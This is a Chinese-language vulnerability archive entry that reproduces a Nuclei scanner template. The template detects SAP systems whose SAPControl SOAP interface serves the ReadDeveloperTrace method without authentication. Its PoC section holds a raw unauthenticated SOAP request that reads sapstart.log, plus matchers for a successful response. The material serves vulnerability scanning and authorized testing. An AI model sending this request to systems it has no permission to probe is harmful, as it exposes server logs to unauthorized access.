---
title: 'sap-readlogfile-disclosure: SAPControl ReadDeveloperTrace Log - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: sap
product: SAP
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-readlogfile-log-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/d-QZE4c13gh7IY4GZ6l6d5wutCr9sHfmaqJpBOHE3t-jfjPxiQIHrwSP-d2byypLWkkC2jaqSrfDny6eqt9JNKs7WxO57_cgClbS07o0LdYDdWxiQKwbhast
references:
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-readdevelopertrace-log-disclosure_28823
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sap/sap-readlogfile-disclosure.yaml
- https://github.com/l4rm4nd/SAP-Nuclei-Templates/blob/main/sap-sapcontrol-readlogfile-log_disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://s4e.io/tools/sapcontrol-readdevelopertrace-log-disclosure-detection-scanner
- https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/sap/sap_mgmt_con_getlogfiles.rb
---

# sap-readlogfile-disclosure: SAPControl ReadDeveloperTrace Log - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d-QZE4c13gh7IY4GZ6l6d5wutCr9sHfmaqJpBOHE3t-jfjPxiQIHrwSP-d2byypLWkkC2jaqSrfDny6eqt9JNKs7WxO57_cgClbS07o0LdYDdWxiQKwbhast) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SAP
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ReadDeveloperTrace web method without authentication.

## PoC

```yaml
id: sap-readlogfile-disclosure

info:
  name: SAPControl ReadDeveloperTrace Log - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ReadDeveloperTrace web method without authentication.
  reference:
    - https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/sap/sap_mgmt_con_getlogfiles.rb
    - https://itsiti.com/csmon/
    - https://sapbasisinfo.com/blog/2017/01/20/sapcontrol-command-funtions-for-sap-hana/
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362959700.html
  metadata:
    max-request: 1
  tags: misconfig,sap,sapcontrol,soap,log,disclosure

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:ReadDeveloperTrace xmlns:ns1="urn:SAPControl">
              <filename>sapstart.log</filename>
            </ns1:ReadDeveloperTrace>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ReadDeveloperTraceResponse"
          - "<lines>"
          - "<item>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a004730450220047f81b758e3623463921613c2ac15ee00ebdd5091637043f29398b3ee7900e4022100e8dfd6c3acff27b8f83a90cb9bc73d726f5d7a920fc7fbb976dc142fa7c19c82:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-readlogfile-disclosure-sapcontrol-readdevelopertrace-log-disclosure.yaml`](../../pocs/2026/2026_sap-readlogfile-disclosure-sapcontrol-readdevelopertrace-log-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-readlogfile-log-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-readdevelopertrace-log-disclosure_28823
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sap/sap-readlogfile-disclosure.yaml
- https://github.com/l4rm4nd/SAP-Nuclei-Templates/blob/main/sap-sapcontrol-readlogfile-log_disclosure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.9
- https://s4e.io/tools/sapcontrol-readdevelopertrace-log-disclosure-detection-scanner
- https://github.com/rapid7/metasploit-framework/blob/master/modules/auxiliary/scanner/sap/sap_mgmt_con_getlogfiles.rb
